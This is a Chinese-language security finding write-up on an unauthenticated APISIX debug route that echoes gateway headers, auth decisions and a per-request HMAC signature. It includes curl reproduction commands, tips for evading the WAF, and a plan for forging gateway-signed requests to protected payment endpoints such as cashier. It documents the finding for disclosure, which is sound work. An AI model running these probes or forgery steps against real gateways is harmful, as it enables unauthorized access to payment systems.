# APISIX 网关未鉴权调试路由 /developer/api/v1/test —— 请求头 JSON 回显

## 0. 结论一句话

生产网关 `gateway.<target>` 的 `GET /developer/api/v1/test` 在**无 Cookie / 无 Authorization / 无任何签名**的情况下返回 200，
把网关注入的转发头、鉴权判定、以及**每请求一个的 `X-Gateway-Signature: v1=<hmac>`** 全部 JSON 回显。
同前缀其他端点匿名一律 401 → 该路由是被单独放行的调试路由，而非全站匿名。

## 1. 前置条件

- 能访问网关域名（HTTPS）。
- 不需要账号、不需要 API Key。
- 请求需带浏览器 User-Agent（部分前置 WAF 对 curl 默认 UA 直接拦截）。

## 2. 请求

```http
GET /developer/api/v1/test HTTP/2
Host: gateway.<target>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
```

curl 等价：

```bash
curl -sS -i 'https://gateway.<target>/developer/api/v1/test' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36' \
  -H 'Accept: application/json, text/plain, */*'
```

## 3. 响应（实测形态）

```
HTTP/2 200
content-type: application/json
（约 912 字节）

{
  ... 全部请求头的键值对 ...
  "X-Gateway": "apisix",
  "X-Forwarded-By": "apisix-gateway",
  "X-Forwarded-Port": "9080",
  "X-Forwarded-Proto": "http",
  "X-Gateway-Signature": "v1=<REDACTED，每请求变化>",
  "X-Authenticated": "false",
  "X-Auth-Error": "Missing Token"
}
```

要点：
- `X-Forwarded-Port: 9080` → APISIX 内部监听端口与容器/节点布局；
- `X-Forwarded-Proto: http` → 网关到上游是明文 HTTP（TLS 在入口终止）；
- `X-Authenticated: false` + `X-Auth-Error: Missing Token` → 直接读出网关的鉴权中间件判定过程与错误分支；
- `X-Gateway-Signature: v1=<hmac>` → 网关对**每个请求**计算的 MAC，是可被外部任意采样的观测点。

## 4. 阴性对照（必做）

```bash
for p in osl/config cashier paymentlink/list notification-settings order-thresholds; do
  printf '%-24s ' "$p"
  curl -sS -o /dev/null -w '%{http_code}\n' \
    -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36' \
    "https://gateway.<target>/developer/api/v1/$p"
done
# 实测结果：全部 401 Unauthorized
```

→ 排除「整个 /developer/ 前缀匿名可用」的解释，定位到 `/test` 这一条被单独放行的路由。

## 5. 影响与升级路径（后者未验证）

已证：网关内部拓扑（产品/内部端口/转发链）+ 鉴权判定过程外泄。

未证但值得探：若上游业务服务信任 `X-Gateway-Signature` 而不再复核用户 token，
则该端点就是一个「任意构造请求形状 → 取回对应 v1= 签名」的签名机，
可以伪造「来自网关的内部请求」。验证方法：

1. 固定其他头，仅改一个可控字段（自定义头 / Path / Query），连打两次，比对新 `v1=` 是否变化 → 判定 MAC 覆盖的消息域；
2. 把取回的 `v1=` 与 `X-Gateway: apisix`、`X-Authenticated: true` 一起带到同前缀需鉴权端点（如 `cashier`），看是否从 401 变 200/业务错误码；
3. 若仍 401，说明上游另行校验用户态 token/JWT，此路判死，记录为负面结论。

## 6. 失败模式排查

| 现象 | 原因 | 处理 |
|---|---|---|
| 403 / 406 | WAF 拦默认 curl UA 或缺 Accept | 换浏览器 UA + `Accept: application/json` |
| 404 | 该网关无此调试路由 | 试 `/debug`、`/echo`、`/api/v1/test`、`/internal/test`；或从前端 bundle / gateway 文档捞路径 |
| 200 但返回 HTML | SPA 兜底 | 看 `Content-Type` 与 body 是否为 `{...}` 头回显 |
| 回显 `X-Authenticated: true` | 自己带了 cookie，或网关全局匿名信任 | 去掉全部凭据重测基线 |
| 签名两次相同 | 签名只覆盖静态串（如 host+key） | 该端点不再是 MAC 观测点，降级为纯信息泄露 |

## 7. 纪律

只做只读取证。拿到签名后不要直接用于转账/建单等写操作，除非已证明信任链且授权明确。
